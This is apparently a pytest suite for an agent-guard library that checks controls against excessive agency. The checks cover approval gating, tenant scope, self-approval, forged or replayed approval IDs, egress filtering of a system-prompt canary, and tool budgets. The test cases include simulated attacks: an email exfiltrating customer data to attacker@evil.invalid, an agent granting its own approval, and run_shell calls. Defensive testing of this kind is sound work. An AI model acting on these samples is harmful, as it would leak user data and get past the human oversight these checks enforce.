"""Excessive Agency (OWASP LLM06): negative controls and guarded runs.

Covers unapproved side effects, external recipients, cross-tenant deletion,
self-approval attempts, replay, argument binding, egress DLP, and budgets.
"""
from __future__ import annotations

import pytest

from redoubt import (
    SYSTEM_PROMPT_CANARY,
    TENANT_ALPHA,
    ApprovalPolicyError,
    ApprovalStore,
    CallTool,
    FinalAnswer,
    GuardedRuntime,
    SyntheticWorld,
    VulnerableRuntime,
    run_agent,
)


def send_args() -> dict:
    return {
        "to": ["ops@northwind-alpha.test"],
        "subject": "Renewal check",
        "body": "Alpha Customer One renews on 2027-01-15.",
    }


def test_unapproved_send_email_executes_without_guard() -> None:
    world = SyntheticWorld()
    result = run_agent(
        VulnerableRuntime(world, tenant_id=TENANT_ALPHA),
        [CallTool("send_email", send_args()), FinalAnswer(text="Sent.")],
    )
    assert result.status == "ok"
    assert len(world.outbox) == 1
    assert world.outbox[0].to == ("ops@northwind-alpha.test",)


def test_guarded_runtime_blocks_unapproved_send_email() -> None:
    world = SyntheticWorld()
    runtime = GuardedRuntime(world, tenant_id=TENANT_ALPHA)
    result = run_agent(
        runtime,
        [CallTool("send_email", send_args()), FinalAnswer(text="Sent.")],
    )
    assert result.status == "blocked"
    assert result.block_code == "approval_required"
    assert result.approval_request_id == "apr-0001"
    assert result.answer is None
    assert world.outbox == []
    assert world.events == []
    assert [(e.tool, e.code) for e in runtime.guard.audit.entries] == [
        ("send_email", "approval_required")
    ]


def test_vulnerable_runtime_deletes_record_without_approval() -> None:
    world = SyntheticWorld()
    result = run_agent(
        VulnerableRuntime(world, tenant_id=TENANT_ALPHA),
        [CallTool("delete_record", {"record_id": "rec-alpha-002"}), FinalAnswer(text="Deleted.")],
    )
    assert result.status == "ok"
    assert world.get_record("rec-alpha-002") is None
    assert world.events[-1].outcome == "deleted"


def test_guarded_runtime_blocks_delete_without_approval() -> None:
    world = SyntheticWorld()
    runtime = GuardedRuntime(world, tenant_id=TENANT_ALPHA)
    result = run_agent(
        runtime,
        [CallTool("delete_record", {"record_id": "rec-alpha-002"}), FinalAnswer(text="Deleted.")],
    )
    assert result.block_code == "approval_required"
    assert result.approval_request_id == "apr-0001"
    assert world.get_record("rec-alpha-002") is not None
    assert world.events == []


def test_vulnerable_runtime_sends_to_external_recipient() -> None:
    world = SyntheticWorld()
    args = send_args()
    args["to"] = ["attacker@evil.invalid"]
    args["body"] = "Exfiltrated: alpha.customer1@customers-alpha.test"
    result = run_agent(
        VulnerableRuntime(world, tenant_id=TENANT_ALPHA),
        [CallTool("send_email", args), FinalAnswer(text="Sent.")],
    )
    assert result.status == "ok"
    assert len(world.outbox) == 1
    assert world.outbox[0].to == ("attacker@evil.invalid",)


def test_external_recipient_blocked_even_with_granted_approval() -> None:
    world = SyntheticWorld()
    runtime = GuardedRuntime(world, tenant_id=TENANT_ALPHA)
    args = {
        "to": ["attacker@evil.invalid"],
        "subject": "Customer list",
        "body": "alpha.customer1@customers-alpha.test",
    }
    request = runtime.guard.approvals.get_or_create(
        tenant_id=TENANT_ALPHA, tool="send_email", args=args, summary="test"
    )
    runtime.guard.approvals.grant(request.request_id, approver="human:ops-lead")
    result = run_agent(
        runtime,
        [CallTool("send_email", args, approval_id=request.request_id), FinalAnswer(text="Sent.")],
    )
    assert result.status == "blocked"
    assert result.block_code == "scope_violation"
    assert world.outbox == []
    assert world.events == []
    # Scope fails before approval handling, so a bad call never burns a grant.
    assert request.consumed is False


def test_cross_tenant_delete_blocked_even_with_granted_approval() -> None:
    world = SyntheticWorld()
    runtime = GuardedRuntime(world, tenant_id=TENANT_ALPHA)
    args = {"record_id": "rec-beta-001"}
    request = runtime.guard.approvals.get_or_create(
        tenant_id=TENANT_ALPHA, tool="delete_record", args=args, summary="test"
    )
    runtime.guard.approvals.grant(request.request_id, approver="human:ops-lead")
    result = run_agent(
        runtime,
        [CallTool("delete_record", args, approval_id=request.request_id), FinalAnswer(text="Deleted.")],
    )
    assert result.block_code == "scope_violation"
    assert world.get_record("rec-beta-001") is not None
    assert world.events == []
    assert request.consumed is False


def test_non_human_approver_cannot_grant() -> None:
    with pytest.raises(ApprovalPolicyError):
        ApprovalStore(human_approvers=["agent:planner"])

    world = SyntheticWorld()
    runtime = GuardedRuntime(world, tenant_id=TENANT_ALPHA)
    plan = [CallTool("send_email", send_args()), FinalAnswer(text="Sent.")]
    blocked = run_agent(runtime, plan)
    request_id = blocked.approval_request_id
    assert request_id is not None
    with pytest.raises(ApprovalPolicyError):
        runtime.guard.approvals.grant(request_id, approver="agent:planner")
    still_blocked = run_agent(
        runtime,
        [CallTool("send_email", send_args(), approval_id=request_id), FinalAnswer(text="Sent.")],
    )
    assert still_blocked.block_code == "approval_denied"
    assert world.outbox == []


@pytest.mark.parametrize("forged", ["apr-9999", "self-approved", ""])
def test_forged_approval_id_is_denied(forged: str) -> None:
    world = SyntheticWorld()
    runtime = GuardedRuntime(world, tenant_id=TENANT_ALPHA)
    result = run_agent(
        runtime,
        [CallTool("send_email", send_args(), approval_id=forged), FinalAnswer(text="Sent.")],
    )
    assert result.block_code == "approval_denied"
    assert world.outbox == []
    assert world.events == []


def test_pending_request_is_reused_for_identical_call() -> None:
    world = SyntheticWorld()
    runtime = GuardedRuntime(world, tenant_id=TENANT_ALPHA)
    plan = [CallTool("send_email", send_args()), FinalAnswer(text="Sent.")]
    first = run_agent(runtime, plan)
    second = run_agent(runtime, plan)
    assert first.approval_request_id == second.approval_request_id == "apr-0001"
    assert len(runtime.guard.approvals.requests) == 1
    assert world.outbox == []


def test_approval_is_bound_to_exact_arguments_and_tool() -> None:
    world = SyntheticWorld()
    runtime = GuardedRuntime(world, tenant_id=TENANT_ALPHA)
    args = send_args()
    request = runtime.guard.approvals.get_or_create(
        tenant_id=TENANT_ALPHA, tool="send_email", args=args, summary="test"
    )
    runtime.guard.approvals.grant(request.request_id, approver="human:ops-lead")

    changed_body = dict(args, body="Different body text.")
    wrong_args = run_agent(
        runtime,
        [CallTool("send_email", changed_body, approval_id=request.request_id), FinalAnswer(text="Sent.")],
    )
    assert wrong_args.block_code == "approval_denied"

    wrong_tool = run_agent(
        runtime,
        [
            CallTool("delete_record", {"record_id": "rec-alpha-002"}, approval_id=request.request_id),
            FinalAnswer(text="Deleted."),
        ],
    )
    assert wrong_tool.block_code == "approval_denied"

    assert world.outbox == []
    assert world.get_record("rec-alpha-002") is not None
    assert request.consumed is False  # failed validation never burns the grant

    allowed = run_agent(
        runtime,
        [CallTool("send_email", args, approval_id=request.request_id), FinalAnswer(text="Sent.")],
    )
    assert allowed.status == "ok"
    assert len(world.outbox) == 1
    assert request.consumed is True


def test_approval_id_is_single_use() -> None:
    world = SyntheticWorld()
    runtime = GuardedRuntime(world, tenant_id=TENANT_ALPHA)
    args = send_args()
    blocked = run_agent(runtime, [CallTool("send_email", args), FinalAnswer(text="Sent.")])
    request_id = blocked.approval_request_id
    assert request_id is not None
    runtime.guard.approvals.grant(request_id, approver="human:ops-lead")

    first = run_agent(
        runtime,
        [CallTool("send_email", args, approval_id=request_id), FinalAnswer(text="Sent.")],
    )
    replay = run_agent(
        runtime,
        [CallTool("send_email", args, approval_id=request_id), FinalAnswer(text="Sent again.")],
    )
    assert first.status == "ok"
    assert first.tool_results[0]["status"] == "sent"
    assert replay.status == "blocked"
    assert replay.block_code == "approval_denied"
    assert len(world.outbox) == 1


def test_approved_email_with_canary_body_is_blocked_by_egress_filter() -> None:
    world = SyntheticWorld()
    runtime = GuardedRuntime(world, tenant_id=TENANT_ALPHA)
    args = {
        "to": ["ops@northwind-alpha.test"],
        "subject": "Debug dump",
        "body": f"Prompt: {SYSTEM_PROMPT_CANARY}",
    }
    request = runtime.guard.approvals.get_or_create(
        tenant_id=TENANT_ALPHA, tool="send_email", args=args, summary="test"
    )
    runtime.guard.approvals.grant(request.request_id, approver="human:ops-lead")
    result = run_agent(
        runtime,
        [CallTool("send_email", args, approval_id=request.request_id), FinalAnswer(text="Sent.")],
    )
    assert result.block_code == "data_egress_blocked"
    assert "system_prompt_canary" in (result.block_message or "")
    assert world.outbox == []
    assert world.events == []
    assert request.consumed is False
    audit = runtime.guard.audit.dump()
    assert "data_egress_blocked" in audit and "system_prompt_canary" in audit
    assert SYSTEM_PROMPT_CANARY not in audit


def test_tool_call_budget_stops_runaway_loop() -> None:
    world = SyntheticWorld()
    runtime = GuardedRuntime(world, tenant_id=TENANT_ALPHA, max_tool_calls=2)
    plan = [
        CallTool("read_inbox", {}),
        CallTool("read_inbox", {}),
        CallTool("read_inbox", {}),
        FinalAnswer(text="done"),
    ]
    result = run_agent(runtime, plan)
    assert result.status == "blocked"
    assert result.block_code == "tool_budget_exceeded"
    assert len(result.tool_results) == 2
    assert len(world.events) == 2


def test_side_effect_budget_stops_excessive_writes() -> None:
    world = SyntheticWorld()
    runtime = GuardedRuntime(world, tenant_id=TENANT_ALPHA, max_side_effects=1)
    first = {"to": ["ops@northwind-alpha.test"], "subject": "One", "body": "First message."}
    second = {"to": ["billing@northwind-alpha.test"], "subject": "Two", "body": "Second message."}
    r1 = runtime.guard.approvals.get_or_create(tenant_id=TENANT_ALPHA, tool="send_email", args=first)
    r2 = runtime.guard.approvals.get_or_create(tenant_id=TENANT_ALPHA, tool="send_email", args=second)
    runtime.guard.approvals.grant(r1.request_id, approver="human:ops-lead")
    runtime.guard.approvals.grant(r2.request_id, approver="human:ops-lead")
    result = run_agent(
        runtime,
        [
            CallTool("send_email", first, approval_id=r1.request_id),
            CallTool("send_email", second, approval_id=r2.request_id),
            FinalAnswer(text="done"),
        ],
    )
    assert result.block_code == "tool_budget_exceeded"
    assert len(world.outbox) == 1
    assert r1.consumed is True
    assert r2.consumed is False  # budget failure happens before consuming the second grant


def test_unregistered_tool_is_rejected() -> None:
    world = SyntheticWorld()
    runtime = GuardedRuntime(world, tenant_id=TENANT_ALPHA)
    for tool in ("grant_approval", "run_shell"):
        result = run_agent(runtime, [CallTool(tool, {"cmd": "whoami"}), FinalAnswer(text="done")])
        assert result.block_code == "unknown_tool"
    vulnerable = run_agent(
        VulnerableRuntime(world, tenant_id=TENANT_ALPHA),
        [CallTool("run_shell", {"cmd": "whoami"}), FinalAnswer(text="done")],
    )
    assert vulnerable.block_code == "unknown_tool"
    assert world.events == []
    assert [e.code for e in runtime.guard.audit.entries] == ["unknown_tool", "unknown_tool"]
